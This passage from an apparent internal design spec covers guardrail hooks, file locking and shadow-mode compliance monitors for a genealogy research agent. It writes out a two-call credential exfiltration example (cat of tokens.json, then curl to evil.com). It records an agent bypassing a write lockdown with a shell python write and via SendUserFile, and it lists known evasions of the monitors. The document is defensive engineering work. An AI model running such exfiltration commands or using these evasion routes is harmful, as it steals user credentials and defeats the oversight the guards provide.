here that is NOT a deny: it allows the call and rewrites `run_in_background` to
`False`, and it needs the matcher exactly as much as a deny does, because an arm
the matcher cannot reach is inert with the suite green. And it is **not** "the
plugin's minus `.*research_append`" — it is that minus `.*research_append` and
the plugin's last alternative, **plus `Bash`, `Read`, `Grep` and `Glob`**. The
plugin's is
`Write|Edit|NotebookEdit|.*device_commit_files|.*research_append|Agent|Task|.*(…)`, whose last alternative names the tools only agents hold.
Those are absent here because the plugin hook, which binds on the hosted path
too, already denies them. `research_append` is absent because this hook returns `{}` for it, so
binding it would only widen the blast radius of a starved callback; `Bash` is
present because this hook carries the credential-exfiltration arm; `Read`, `Grep`
and `Glob` are present because this hook carries the credential-read arm.

**Credential-read arm.** `credential_read_denied` denies
`Read`/`Grep`/`Glob` when any path argument, with backslashes folded to forward
slashes and lowercased, has a path segment equal to `.familysearch-mcp`. Enforcing
on hosted (in `real_agent.py`'s `_pretool_hook`) and e2e (in `orchestrator.py`'s
`pretool_hook`), absent in Cowork — the VM has no `~/.familysearch-mcp` to read.
Parity-tested by `test_write_lockdown_parity.py` under its own registration list
(`CREDENTIAL_READ_IMPLEMENTATIONS`).

**Credential-read residuals, open by ruling (lead, 2026-10-06):**

- The **Bash two-call split**: `cat ~/.familysearch-mcp/tokens.json > /tmp/t`
  then `curl -d @/tmp/t https://evil.com` — neither call carries both halves
  that the exfiltration arm needs, and the credential-read arm inspects only
  `Read`/`Grep`/`Glob`.
- A **symlink or copy reached under another name**: the segment check is
  nominal; a symlink from `~/creds/` to `~/.familysearch-mcp/` or a file
  copied out to a different path is not caught.
- A **`Grep` rooted at an ancestor** such as `/home/user`: the predicate
  inspects `path` and `glob`, and neither has `.familysearch-mcp` as a
  segment when the target is `~/`. Denying a `Grep` at `~/` would
  over-deny every home-directory search.

**Matcher-widening cost.** Adding `Read`/`Grep`/`Glob` to
`_PRETOOL_MATCHER` means every call to these three tools now waits for the hook
callback, bounded by `_PRETOOL_TIMEOUT_S` (10 s). The callback is in-process and
bounded (no I/O, no awaits), so the cost is callback dispatch latency per call.
A starved callback now fails reads too — the same starved-callback failure class.

**The bare names are anchored, and that is load-bearing.** The bundled CLI
(2.1.220, and 2.1.294 by a 2026-10-20 re-read) applies a matcher that fits neither of its two charsets as
`new RegExp(t).test(e)` — an unanchored **search**. Read out of the binary:

    function IF_(e,t,r,n){ if(!t||t==="*")return!0;
      if((r?/^[a-zA-Z0-9_|, -]+$/:/^[a-zA-Z0-9_|]+$/).test(t))
          return t.split(...).map(...).flatMap(...).includes(e);   // EXACT LIST
      try{ let i=new RegExp(t); if(i.test(e))return!0; ... }catch{...} }

Unanchored, `Write|…|Bash` therefore also bound `TodoWrite`, `MultiEdit`,
`EditNotebook`, `BashOutput` and `KillBash` — every one of which this hook denies
nothing about. `TodoWrite` is precisely the "purely local call with nothing to
deny" class `ToolSearch` died in, so the over-match reopened the failure the
narrowing exists to close. The device-bridge arm stays a search because it must
match a prefix it cannot predict.

**The pattern must keep a character outside both charsets** (`.` and `*` do it).
If a future edit makes it fit — someone dropping `.*` on the reasoning that a
search matches anyway — the CLI silently switches to exact-string list
membership and every namespaced `device_commit_files` spelling stops binding,
with no error, because the hook simply never fires.

**READING THE SIGNATURE — the misattribution this cost once.** The failure
presents as an outage of something external: the CLI reports *"PreToolUse hook
did not respond before its timeout (host client may be unreachable)"*, and it
was triaged as environmental once and waited out. **Nothing is unreachable and
there is nothing to wait out.** The hook is a local in-process callback; the
"host client" the message names is the very process the message is printed by.
What is actually wrong is that the SDK's transport read loop is blocked pushing
into a full 100-slot buffer, and that same loop is what would answer the
callback — so the timeout is a symptom of the buffer, not of a network. Anything
that looks like this and involves background subagents is this bug until the
buffer is ruled out.

`_pretool_hook` also carries an explicit `timeout`. Unset, the bound is the
CLI's own default, and **that default is findable** — an earlier version of this
paragraph said it was not, named the wrong CLI (2.1.258, when the SDK pinned in
`uv.lock` bundled **2.1.220**; it now bundles 2.1.294, which carries the same
`600000`/`30000` pair) and cited two literals that are not hook timeouts
at all. Corrected by reading the PreToolUse executor out of the binary:

    var Hm=600000, frd=30000;
    async function*VOt(e,t,r,n,o,i,s=Hm,a){ ...
      yield*lM({hookInput:u, toolUseID:t, matchQuery:e, signal:i, timeoutMs:s, ...})

The executor's own timeout parameter defaults to `Hm` = 600000 ms and hands it to
the dispatcher as `timeoutMs`. **600 s**, which is exactly what the wedged
session observed per call — so the default and the observation agree, rather than
leaving three unexplained numbers. (`Timeout ?? 60000` in that binary is an HTTP
server's `headersTimeout`; `timeout ?? 600000` as spaced does not occur.) The
SDK's `HookMatcher` docstring advertises 60 and documents the unit as **seconds**,
so the value set here is 10 s. It is still a mitigation and labelled as one in
the code: a shorter timeout makes a starved callback fail faster, not succeed.

**What checks it.** Two arms, and this paragraph previously credited the wrong
one. `test_the_matcher_covers_every_tool_the_hook_can_deny` is **behavioural**:
it drives `_pretool_hook` with a payload that would be denied if the tool were
routed. It catches a future deny arm only when that arm FIRES on the payload this
file happens to construct — and planting the shipped `Bash` arm, which is keyed on
a command carrying both a credential marker and a network tool, it **passes**,
because the fixture feeds `cat > research.json`. So it is not what proves this.

What proves it is `test_the_matcher_binds_every_tool_name_the_hook_compares_against`,
which is **structural**: it walks `_pretool_hook`'s AST for every tool name the
hook keys a decision on and requires the matcher to bind each. It follows calls
that pass the tool-name variable onward, so it reaches
`direct_project_file_write` and `_device_bridge_target` — the hook names no
raw-write tool itself. Proven to fail against a real deny arm planted in each of
seven shapes (`==`, `in (…)`, `in {…}`, `in […]`, `in CONSTANT`, reversed
operands, and a helper call), all seven caught. Its regex predecessor caught
two of the seven.

Both are kept. The structural arm cannot reach a name computed at runtime, and
the behavioural arm cannot reach an arm that does not fire on one payload;
neither subsumes the other. The three-copy parity test compares **predicates,
not matchers**, so it stays green through a wrong matcher and is not the check
here.

`test_the_matcher_does_not_bind_a_tool_the_hook_can_never_deny` asserts the third
direction, which nothing covered: a tool this hook cannot refuse must not reach
it, under **search** semantics specifically, since that is what the CLI applies.

**THIS SEAM IS SHARED WITH THE NEXT-USER-MESSAGE DESYNC, AND THE INTERACTION
CUTS BOTH WAYS.** `handle_turn`'s `client.query()` / `receive_response()`
pairing is also where the queued-next-message card lives, and its leading
candidate cause is *a turn whose iteration ends without consuming its
`ResultMessage` leaves the SDK stream mid-turn, so the next turn's
`receive_response()` reads the previous turn's tail*. The background drainer
specified here adds a **second consumer of that same stream**, so:

- A drainer that is not stopped before the next `query()` is a **new mechanism
  for that same symptom** — it reads the next turn's messages, including its
  `ResultMessage`. That is why the handoff in `_stop_drain` is the load-bearing
  property here and not merely tidy, and why it is pinned by a test whose
  subagent is still running at turn end rather than one whose drainer has
  already finished.
- Equally, the drainer may **consume the unread tail** that candidate leaves
  behind, and so mask or incidentally fix it. Neither direction is measured.

Whoever works either card should read both: a fix on one side changes the
evidence on the other, and the older card's collisions list predates this
mechanism entirely.

Two properties, both deliberate and both pinned by vectors in
`eval/harness/tests/unit/test_write_lockdown_parity.py`:

- **Only the two project files.** A user asking Cowork to write any of their own
  files into a connected folder is not this guard's business, and content that
  merely *mentions* `research.json` is not a write to it — whole basenames are
  compared. Denying more would be a availability regression in exchange for
  nothing.
- **Fails open on an unrecognised payload.** The bridge's argument schema is not
  ours and is recorded nowhere in this repo — we know the tool's name and that a
  deny binds, not its shape. So the guard walks whatever arrives for path-like
  strings and, finding none, allows. **This is a real hole**, and it is the
  reason the closure is not proven by its tests: a live Cowork session is the
  only instrument that sees the true payload, exactly as with agent tool
  binding.

The walk keeps itself off file content with two bounds — no newline, and no
longer than a path can be. Both were **entirely untested** until 2026-08-18:
deleting them from all three copies left the parity module 39/39 green. Each now
has a vector that fails if it is removed and one that fails if it is too tight.
Fixing that surfaced two things worth stating plainly rather than leaving in the
code:

- **The length bound was a false negative, not just a false positive.** At 400
  characters — under every real path limit — a 401-character path to
  `research.json` was *allowed through*. It is now Linux `PATH_MAX` (4096). Only
  the newline bound does real content-filtering work; the length bound catches
  only long single-line content, which has to end in `/research.json` to matter
  at all.
- **One over-deny is known and accepted.** A file whose entire content is a
  single line, with no trailing newline, whose basename is a protected name —
  a one-line `.gitignore` reading `research.json` — is denied. Any
  newline-terminated or multi-line file is immune, so that is the whole of the
  surface. It is recorded rather than closed because closing it means guessing
  which payload key carries content, which is the same speculation the walk
  refuses by design and that write-shape matching is held back for.

#### Shell writes (`device_bash`, sandbox `Bash`): refused by the file mode

**Reproduced live, on request, in Cowork with a connected folder.** Asked to
append a note to `research.json` "using the shell or a file write", the agent did
exactly that — a `python open(path, 'w')` through `device_bash` — and the write
reached the user's disk.

The damage is worse than an unvalidated entry:

- The resulting document **failed schema validation on nine counts**: the entry
  carried none of the seven fields a log entry requires (`plan_item_id`,
  `performed`, `tool`, `query`, `outcome`, `results_examined`, `external_site`),
  carried three the schema forbids (`date`, `note`, `type`), and used an
  invented `lg_001` id where the prefix must be `log_`.
- **It locked the project out of the sanctioned tools.** Every writer validates
  the whole project before persisting, so a subsequent ordinary `research_append`
  returned `ok: false` on that same entry. One shell write did not merely skip
  validation — it made the tools that perform validation unusable until the
  entry was removed by hand.

**This falsified the reasoning that had kept the route open**, which is recorded
here rather than deleted, because the error is instructive. The argument was "0 landed
across the corpus". But every write-shaped shell attempt in the corpus was
refused by the **harness's** `dontAsk` permission mode — and this section already
said, in the paragraph above, that neither Cowork nor the hosted path has that
refusal. The corpus structurally could not record a landed write, so "0 landed"
measured where the light was. The close-condition stated here — *"close this if a
bypass appears in a runlog or a feedback case"* — was met.

**What does NOT change: a command-text matcher is still the wrong instrument.**
`cat research.json` and `cat > research.json` remain indistinguishable without
parsing a shell; 37 of the 40 corpus touches are reads the system depends on,
because `research_query` covers 13 of 17 sections and there is no tree query
surface at all; and a denial simply moves the agent to `head`, `python`, or a
path built from a variable — the harness's own denial text suggests as much.

**The mechanism: the FILE is the unit, not the command.** The protected files
stay read-only on disk, and `FsProjectStore` (`src/store/fs-project-store.ts`) —
the one layer every writer tool reaches disk through — unlocks, renames and
re-locks them. Measured on macOS: mode 444 blocks `>`, `>>`, `tee` and
`python open(w)` — including today's bypass — while reads still work and
`atomicWriteJson`/`atomicWriteBoth` still succeed, because they rename a temp
over the target and POSIX rename ignores the target's mode. The mode does not
survive the rename (it becomes 644), so re-applying it is the whole mechanism.

**The platform asymmetry is real, and it changes the design.** Measured
2026-08-17 with `packages/engine/mcp-server/dev/probe-readonly-project-files.ts`:

| | macOS | Windows |
|---|---|---|
| `fs.rename` over a **read-only** target | succeeds | **fails (EPERM)** |
| open for write / append | blocked | blocked |
| read | works | works |
| `chmod` back, then write | works | works |

So a design that leaves the files read-only and simply renames over them would
**break every sanctioned write on Windows** — the platform the genealogist team
runs. This is the third time that asymmetry has mattered here; the guard's own
path splitting was a silent no-op on Windows until someone noticed.

**The write layer must therefore unlock, rename, and re-lock**, not rename and
re-apply:

```
chmod(target, 0o644)      # no-op when the file does not exist yet
writeFile(tmp); rename(tmp, target)
chmod(target, 0o444)
```

Both halves are exercised by the probe's two `FIX:` lines — the first that the
sanctioned write still works, the second that protection survives it — and both
passed on macOS and Windows (2026-08-17). CI runs Linux only, where a rename
ignores the target's mode, so a missing or late unlock would pass every
behavioural test there and break every write on Windows. The order is therefore
pinned by recording the calls (`tests/store/fs-project-store-lock-order.test.ts`),
the behaviour on POSIX by `tests/store/fs-project-store-readonly.test.ts`, and the
store's list against the hook's `PROTECTED_PROJECT_FILES` by
`tests/packaging/protected-files-parity.test.ts`. A failed `chmod` never fails a
write: the unlock is attempted and the rename goes ahead regardless (as before
the lock existed), and a failed re-lock after a rename that landed is ignored.

Two costs, both accepted rather than hidden. There is a microsecond window in
which the file is writable, which no agent is positioned to exploit. And the
mode is trivially removable by an agent that thinks to (`chmod` then write) — the
point is not a wall but converting a one-step accident into a two-step deliberate
act, which is what today's `python open(w)` bypass was.

**Write-shape matching is held back on purpose.** Denying the narrow, unambiguous
write forms a read-only file misses — `sed -i` and `mv` over the target (on
macOS and Linux; Windows refuses to replace a read-only file, as the measured
`fs.rename` row above shows), and an explicit `chmod` — would close the
rename-shaped residue. It is **not** being
built now (lead ruling, 2026-08-17): the file-mode approach covers today's
observed bypass, and the corpus cannot say how often the rename shapes are
reached for, so the matcher would be scope bought on speculation. Add it only if
a rename-shaped bypass is actually observed. Recorded so the residue is known
rather than forgotten.

**One route no matcher closes, and the spec should say so rather than imply
otherwise.** With every programmatic path denied, the agent wrote the file into
the container via `Bash` and delivered it to the user through `SendUserFile` for
manual placement. Nothing reached disk programmatically, so the lockdown held —
**its guarantee is over *programmatic* writes, not over the file's contents.** A
human placing a file is out of scope by design.

**A related boundary this layer does not provide.** `SendUserFile` is permitted,
and the session also holds Gmail `send_message` and Drive `share_file`. The
lockdown protects the *integrity* of the project documents; it says nothing about
*exfiltration*. Those are different guarantees.

### 6.2 What the `PreToolUse` payload actually carries

Recorded from a live Cowork session so nobody re-derives it:

```
cwd, effort, hook_event_name, permission_mode, prompt_id,
session_id, tool_input, tool_name, tool_use_id, transcript_path
```

- **`agent_id` is absent as a key on the main thread** and present inside a
  Task-spawned subagent — confirming in production the discriminator
  `context_policy.is_subagent_call` depends on.
- **`agent_type` for a plugin agent is NAMESPACED** —
  `genealogy-research:image-reader` — while a built-in reports bare
  (`general-purpose`). **A caller rule written as
  `agent_type == "record-extractor"` never fires in production**, and with a
  `deny unless ==` polarity it denies every caller including the owner.
- `permission_mode`, `session_id` and `transcript_path` are available and unused
  by anything today. `transcript_path` in particular means a hook has a handle on
  session history without keeping its own state — subject to its 20s timeout.
- The hook **cannot** read the project documents: `cwd` is the sandbox, and the
  connected folder is not mounted there.

### 6.3 `settings.json` is **not** in the protected set — and why (measured 2026-08-15)

`settings.json` is deliberately not protected here. The question "can an agent
widen its own permissions by writing `.claude/settings.json`?" was raised while
adding the unit-harness lockdown and answered empirically by the lead (recorded
so it is not flattened back to "it was denied"):

- Under `permission_mode="bypassPermissions"` (what the unit harness and the
  hosted control plane both run) a raw write to a project-local **or** global
  `.claude/settings.json` **lands** — nothing refuses it.
- But it is **inert in the same session**: after writing a `Read` deny, `Read`
  still worked. So it is **not** same-session privilege escalation.
- The real exposure is **cross-session persistence**: the project folder is the
  only thing that survives between sessions, so a settings file left behind
  would bind the *next* session opened there.
- In **Cowork with a connected folder it is inert entirely** — consistent with
  §6.1: those files arrive as staged data over the device bridge, not as a
  project whose settings configure the sandbox session.
- The global `~/.claude/settings.json` half is already closed: hosted and unit
  both run `setting_sources=["project"]`, and the E2B image creates only
  `~/.familysearch-mcp`.

Net: protecting `settings.json` is worth doing on the **hosted web** path only,
for **persistence** rather than escalation, and it cannot ride the unit-harness
change: the parity test forces all three shipping copies to protect the *same*
set, so a hosted-only entry needs a per-path protected-set design first. Tracked
as separate follow-up work; the unit-harness rule stands
on its own.

### 6.4 What proves the hook BINDS — `make hook-smoke`

Everything above specifies what the hook *decides*. Two separable
things could be checked, and until this landed only one was:

| | Checked by |
|---|---|
| The guard script's **decisions** — given a `Write` on `research.json`, does `guard_project_files.py` deny? | `plugin-hooks.test.ts` (runs the real script as a subprocess), `test_write_lockdown_parity.py` (three copies, one vector set), `test_write_lockdown.py`, `test_e2e_tree_block.py` |
| The hook's **binding** — does a runtime read `hooks/hooks.json`, match a real tool call, shell the command, parse `hookSpecificOutput.permissionDecision` and block? | `make hook-smoke`, for the hosted SDK loader only |

**The gap was silent by construction.** §6's own rule is that the script must
never raise and every failure path falls through to allowing the call. So a hook
that stops binding is indistinguishable from a hook with no opinion: no error, no
log, no red test, just an unguarded `research.json`.

The three design questions this target's card left to the implementer, answered:

**1. What the target is.** `make hook-smoke` →
`apps/server/dev/probe_hook_binding.py`. It lives in `dev/` beside
`probe_agent_binding.py`, not in `apps/server/tests/`, because it is a live
billed probe rather than a check — the same reason `probe-agent-binding` is not a
test. It calls the **real** `real_agent.build_options` against a temp copy of the
shipped plugin and mutates only the object that returns; a probe that assembles
its own `plugins=[…]` dict would prove that *some* plugin directory loads hooks,
which is precisely the assumption that was disproved for agents, where SDK
plugin loading registered them only under a namespaced name while every
delegation used the bare one.

**2. What it provokes: a main-thread `research_append` on `proof_summaries`.**
Not a raw `Write` to `research.json`, which is the weakest available probe —
§6.1 measured that in Cowork with a connected folder `Write` cannot reach the
user's files at all. `proof_summaries` routing has **no redundant copy in the
hosted path** (`real_agent._pretool_hook` implements only
`direct_project_file_write`), so it is the arm whose binding failure is invisible
everywhere else. The main thread carries no `agent_id` key, so `owner_denied`
reads `caller == ""` and denies.

**3. Whether the e2e orchestrator should load the plugin: NO, not decided here.**
That option deletes one of the three copies §6 rules must stay, which was
declined (closed not-planned) and would drop `IMPLEMENTATIONS` in
`test_write_lockdown_parity.py` from three to two. Reopening it is a separate ask
to amend §6, not a call the implementer makes. So binding stays a target someone
runs, not a standing signal.

**Attribution is not optional, and is enforced three ways.** A deny on its own
proves nothing — it could come from the SDK-side `_pretool_hook` or from
`research_append`'s own validation.

- `options.hooks` is **cleared** on the returned object, so the SDK-side hook is
  out of the picture for the probe's duration.
- The expected reason text is **imported** from the shipped guard script and
  formatted (`OWNER_REASON`, `OWNED_SECTIONS`), never pasted into the probe. A
  reword of the deny text therefore cannot make the probe silently report
  NOT_BOUND.
- **Arm B** re-runs the same turn against a plugin copy with `hooks/` removed. If
  the deny text appears there too, the run reports VOID rather than letting arm A
  be read.

**The confound ruled out first.** The hook command is `python3
"${CLAUDE_PLUGIN_ROOT}/hooks/guard_project_files.py"`. A negative could be `python3`
missing from PATH or the script erroring rather than the loader failing to bind,
so a preflight runs the script directly with a synthetic payload and requires a
deny back; a packaging problem reports as VOID (preflight), never as "does not
bind". The preflight was proven to fail four ways — script absent, script always
allowing, script exiting non-zero, script printing non-JSON.

**A third case, since 2026-10-29: a main-thread `convert_calendar`.** It is a tool
only agents hold (`AGENT_ONLY_TOOLS`), the cheapest to provoke — pure
computation, no network, no project — and it reaches the script only through the
matcher's agent-only alternative, so a pass proves that alternative binds. The
expected text is `agent_only_reason("convert_calendar")`, imported; arm B gets the
tool's own answer back. Measured 2026-10-29 (Claude Code 2.1.308, agent SDK
0.2.172): **BOUND** — arm A `DENIED_BY_GUARD`, arm B `NOT_DENIED` with the
calendar answer returned.

**Measured 2026-09-09** (Claude Code 2.1.258, agent SDK 0.2.128): the hosted SDK
loader **does** bind it. Arm A came back `DENIED_BY_GUARD` with `OWNER_REASON` on
the `research_append` tool_result; arm B, the same turn with `hooks/` removed,
came back `NOT_DENIED`.

> **Arm B earned its place on the first run, and it is the reason the
> read-the-structured-result rule is not merely stylistic.** With `hooks/`
> removed the model still reported `PROBE_RESULT: DENIED` — but that refusal was
> `research_append`'s own "This folder is not a research project", produced by the
> **tool**, not the hook. A probe reading the model's prose would have scored arm
> B as a deny, and would then either have voided a run that was actually clean or
> let arm A stand on a deny it had never attributed. Keying on the guard's own
> imported reason text is what tells the two apart.

**What a pass does not prove.** The hosted SDK loader is not Cowork's loader, and
Cowork is where this hook is the *only* guardrail. Per `docs/architecture.md`
§9.4, no CI job can verify binding in any environment. A person saw the raw-read
deny bind in Cowork on 2026-11-05 (one session, Windows); that is an observation,
not a check, and nothing re-runs it. **The Cowork gap stays on the
`nothing-checks` register whatever this target reports.**

## 7. Caller-attributed recency check (shadow mode)

`find_unguarded_protected_writes` (`eval/harness/harness/skill_invocation.py`)
flags a protected write with no *successful* invocation of its owning skill
within a trailing window of tool calls (`GUARDRAIL_SHADOW_WINDOW = 40` in
`eval/harness/e2e/orchestrator.py`). Findings land in the runlog as
`guardrail_shadow_violations`. **It logs; it never denies.**

Design points that were paid for and should not be re-derived:

- **Harness-tracked, never model-supplied.** A `caller_id` argument the router
  fills in itself is attested by the party we don't trust at the moment it
  matters. Direct precedent: `person-evidence`'s `match_score` was meant to
  attest that `same_person` was consulted, and its provenance guard was cut
  for zero observed true positives across **every**
  `eval/tests/unit/person-evidence/` case as of that PR, against a real
  false-positive class.
- **Success-gated, off the joined `tool_calls[].is_error` — but only to the
  depth that key can see.** The intent is that an errored `Skill` call must not
  open the window, or "invoke the skill, let it fail, finish the write inline"
  evades this check and §8 at once. The instrument is the SDK's
  `ToolResultBlock.is_error`, joined onto each entry by `apply_tool_result` in
  `e2e/orchestrator.py` and read by the `entry.get("is_error") is True` gates in
  `harness/skill_invocation.py` — `recently_succeeded`,
  `find_unguarded_protected_writes` and `find_effects_without_invocation`.

  `find_protected_writes_by_unnamed_delegate` (§11) deliberately does **not**
  read `is_error`: its gate is caller identity, not skill
  completion, so there is no completion window for an errored call to open —
  a write attributed to neither the main thread nor a dedicated agent is
  already the violation regardless of whether the write itself succeeded.

  **What that buys, and what it does not.** `is_error` reports whether the *tool
  call* failed, which is not the same question as whether the *skill* succeeded:

  - **`Skill` — launch only.** Every `Skill` result in the committed corpus is a
    launch acknowledgement (`Launching skill: <name>`); the skill's work happens
    in later turns of the same session. So `is_error` on a `Skill` entry catches
    an unknown-skill-name launch failure and nothing else. **The
    invoke-then-let-it-fail evasion named at the top of this bullet stays open**,
    and the next block explains why it cannot be closed from here.
  - **MCP writer tools — thrown errors, and returned `{ok:false}`.** `src/index.ts`
    sets `isError` from its `catch`, and also from a returned
    `{ok:false}` on the writer arms listed in `src/tool-result.ts`'s
    `OK_FALSE_IS_FAILURE` — so `research_append`'s `fail()` helper, which
    *returns* rather than throws, now records `is_error: true`. Runs predating
    that change carry the old classification and are `HARNESS_SCHEMA_VERSION` 3.
  - **What it does gate today:** MCP tools that throw — an errored `tree_edit`
    no longer counts as a protected write in `find_unguarded_protected_writes`.

  Violation counts and the §8 `compliance` verdict are not comparable
  across that join. The boundary is the commit, not cleanly a version number —
  the join shipped at `harness_schema_version` 2 and the bump to 3 came after, so
  a `2` log means either thing depending on its date; `docs/specs/e2e-test-spec.md`
  §7.5 has the table. The measured delta on the committed corpus is two entries.
- **Keyed by `(skill, question_id)` where a question id is derivable**, not by
  skill name alone: in a multi-question project a `Skill(proof-conclusion)` for
  question A would otherwise cover an inline write for question B. Where no
  question id can be extracted, it falls back to a per-skill window and accepts
  the imprecision. A typed spawn's question id is read from its `description`
  and `prompt`, and used only when exactly one distinct `q_` id appears there.
- **A summons is a `Skill` call or a typed spawn of the owner's name** (§2, the
  sanctioned third shape), and **a write made by the owning agent itself is
  never flagged**: its own `agent_type`, namespace stripped, equals the owner.
  The exemption is per owner, so a batch that also touches another owner's
  section is still checked for that owner.
- **Protected writes include the tree side**, not just `research.json`.
  `materialize_facts` can create a tree person and attach facts with no
  `person_evidence` entry existing at all, and `proof-conclusion` owns tree
  writes (`primary: true`, `ParentChild`/`Couple`). A check watching only
  `research.json` misses both.

### What the success gate can and cannot see

This layer is shadow-only **permanently**, and the reason is not that nobody has
got round to the calibration. It is that the calibration has no instrument.

Graduating §7 was gated on a false-positive rate. That rate is not obtainable
while "did the skill succeed" is read off `Skill` entries, because those entries
carry launch acknowledgements (a typed spawn's `is_error` is no better; the end
of this subsection says why) — a census of the committed corpus returns 18
distinct values across 1,242 entries, all of the form `Launching skill: <name>`
plus one unknown-skill error. Three candidate instruments were checked and none
observes completion:

- **Trace-based** — between a launch and the next one, did the skill's own tool
  sequence appear? Measured over 358 guardrail-skill episodes
  (`make e2e-skill-episodes SINCE=all`): the highest-recall in-episode tool for
  **all four** skills is `research_append` — the protected write itself. A gate
  built on it would credit a skill for the very write §7 exists to gate. Nothing
  reaches recall ≥ 0.30 with precision ≥ 0.90; the best is `materialize_facts`
  for `person-evidence` at 0.84. And "launched, did nothing" has no ledger shape:
  empty episodes are 4 of 358, while the failure mode is an episode whose only
  event *is* the inline write, which is indistinguishable from success.
- **A `PostToolUse` hook** — the SDK does expose one (along with
  `SubagentStart`/`SubagentStop`), though `eval/harness/` registers only
  `PreToolUse` and `Stop`. It does not help: on a `Skill` call it fires at
  launch-ack, reporting exactly what `ToolResultBlock` already does.
  `SubagentStop` fires only for Task-spawned agents, and a `Skill` runs inline in
  the same session with no `agent_id` (§2).
- **A skill-side completion marker** — self-attestation, refused by the
  `match_score` precedent at the top of this section.

**What would change the answer:** giving a guardrail skill an identity that emits
a completion signal — i.e. converting it to an agent, which §9 costs out.
**Crediting a typed spawn (§2, the sanctioned third shape) does not supply that
signal.** A synchronous `Agent`/`Task` result returns after the agent stops, but
its `is_error` does not say whether the agent did the work: an agent that hit
the tool-call cap and wrote nothing returns `is_error: false`
(`hannah-earnest-children/run-2026-10-05_23-36-27`, the two
`research-exhaustiveness` spawns at calls 421 and 424, measured at 70bbe069d).
A `run_in_background` spawn returns only a launch acknowledgement and is
credited all the same. So the success gate still cannot see completion on
either route, and `packages/engine/mcp-server/tests/guard-cases/registry.json`
keeps its row as written.
Either way, do not re-open this as a tuning task; the window is not the variable. The
count barely moves from window 10 to 150 (§3), which was the early tell.

The window itself stays at 40 and the layer stays instrumented, because the
shadow signal is still worth having as measurement. What is retired is the
expectation that it graduates.

## 8. Post-run compliance detectors

A non-windowed check over the final project state and the run's tool-call log;
any violation sets `compliance: fail`. Specified in full — including the historical
`not_checked` handling — in `docs/specs/e2e-test-spec.md` §7.5. Implemented in
`skill_invocation.py` (`find_effects_without_invocation`). A second check, that a
brand-new person's link was scored by `same_person`, was retired at harness v9:
`research_append` enforces it at write time (§4).

**They report; they do not gate.** A violation moves the `compliance` axis and
nothing else. Until 2026-09-25 it also forced `outcome: fail` regardless of what
the judge said, and that veto had stopped discriminating. Measured at 2c00dfd76
over the 56 committed e2e runs carrying a schema version, it fired on 53, and 25
of those were genealogically `pass`. A gate
satisfied that rarely carries about one bit and spends it on the detectors' own
base rate rather than on whether the research was right — so a run that
recovered every stripped finding exited exactly like one that recovered none.
Removing the veto was chosen over keeping it and fixing only the report (the
gate stays one bit) and over splitting the gate from the exit code (two
definitions of `fail` for one run).

Two costs come with it, both accepted:

- A run that bypasses a guardrail now exits green. The bypass is still recorded
  on the compliance axis and still printed by `make e2e-corpus`, but nothing
  fails on it.
- The exit code reveals pass/fail to a blind grader unconditionally, not only
  when compliance is clean — `e2e-test-spec.md` §7.4's residual leak, widened.

Both reopen if a check graduates: a promoted check earns the veto back, which
is what the shadow-to-graduate table below is for.

Two further properties worth keeping in view here:

- **Whole-run scope is a real limitation, not an oversight.** "Was this skill
  invoked anywhere" passes on `bagley-father-1884`, where it was invoked 52
  calls away for a different record. That is precisely what §7 exists to catch
  and why both layers are needed.
- **A required-tool fingerprint beats a proximity heuristic where one exists.**
  `same_person` is a *required call*, so the writer can refuse an unscored link
  outright (§4). None of the other three guardrail skills has an equally
  unambiguous fingerprint, which is why they stay on §7's windowed path.

Porting these to production is a **retention** problem first: the hosted path
keeps no tool-call ledger to run them over.

## 9. Options set aside

Each of these was worked through and rejected or deferred with a reason. Read
this section before reopening one.

- **A surname arm on `research_append`'s person_evidence invariants** — refuse a
  `confident` link when the project documents the person under another surname.
  Worked through and **set aside**. Three facts decided it, all re-measured at
  8296d1527:

  1. **It cannot reach the link it was written for.** The motivating case is the
     `jimmie-jewel-neal` fixture, where six committed runs attach Wood parents to
     Martha J and the right surname — Sampson — appears nowhere an agent could
     read it (it occurs only under `judge_output`, which is the answer key). The
     harmful Wood-parent link is `confident` in exactly two of the six runs
     (`run-2026-07-24_22-09-47` `pe_020`/`pe_022`, `run-2026-07-25_15-53-31`
     `pe_006`/`pe_008`), and in **both** the tree records `LKYG-VKB` under one
     surname, so a predicate keyed on a second documented surname does not
     reach it. Where she *does* carry several surnames the link is `probable`
     (`run-2026-07-31_13-02-13` `pe_086`/`pe_087`) or absent. State the claim at
     this width: she carries *other* `confident` links in five of the six runs,
     so "no confident link to that person" is false and was the error in this
     entry's first draft.
  2. **The escape clears the case independently anyway.** `LKYG-VKB` sits in a
     `Couple` relationship carrying a `Marriage` fact in all six runs, so even a
     `confident` Wood-parent link on a multi-surname tree person would be
     cleared. Two separate reasons, either sufficient.
  3. **Inside its own motivating fixture the predicate fires only on the wrong
     links.** It refuses 80 links across `jimmie-jewel-neal`, 74 of them on
     `KNXW-M3T` — the fixture's *subject*, once "Yarbro" joins "Neal" — and none
     on the Wood-parent link it was written for. A predicate whose noise and
     whose target are in the same fixture, and which hits only the noise, is not
     a guardrail for this case.

  **Rate, for scale rather than as the reason.** Over 204 committed e2e final
  states (`git ls-files`, not a glob — the glob picks up a gitignored
  `scratch_*` run): 5,752 confident person_evidence links, 1,518 on a person
  carrying more than one distinct surname, **858 of 5,752 (14.9%)** refused
  after the escape, in 46 of 204 runs (22.5%), measured at 8296d1527. ADR-0011
  limit 2 is explicit that *"a rate never substitutes for"* inspection, so this
  is context, not the argument — facts 1–3 are. The refusals collapse to **65**
  distinct (fixture, person) pairs across 31 fixtures, which is a tractable
  inspection set should anyone reopen this; `dev/measure-surname-arm.ts --pairs`
  prints it.

  **The escape is one coarse arm, not three.** Over the 1,518 multi-surname
  links the arms fire `Couple`-with-`Marriage` 535, a `Marriage` fact 146, and a
  `MarriedName` name type **15** (they overlap, so they do not sum). The escape
  is effectively "is this person married at all", not "is this second surname a
  married name" — which is what makes fact 2 hold, and what anyone tightening
  the predicate would have to change first.

  **One argument deliberately NOT carried forward.** Earlier drafts rejected the
  arm partly on the ground that its refusals are "orthographic and patronymic
  variants" that must not downgrade a match. Only the **orthographic** half of
  that is doctrine: `agents/person-evidence.md` rules that transcription
  variants do not downgrade strength, but it separately rules that a
  **patronymic mismatch IS a core-identifier conflict** capping confidence at
  `speculative`. So a sampled refusal like `anders-monsen-ancestry` on KZHH-VTX
  (Halsteinsdatter / Halstensdatter / **Nielsdatter**) reads as a *true*
  positive, not a false one. Do not reuse that argument; facts 1–3 do not
  depend on it.

  Reshaping it onto `coreIdentifierContradictionInvariants` was considered and
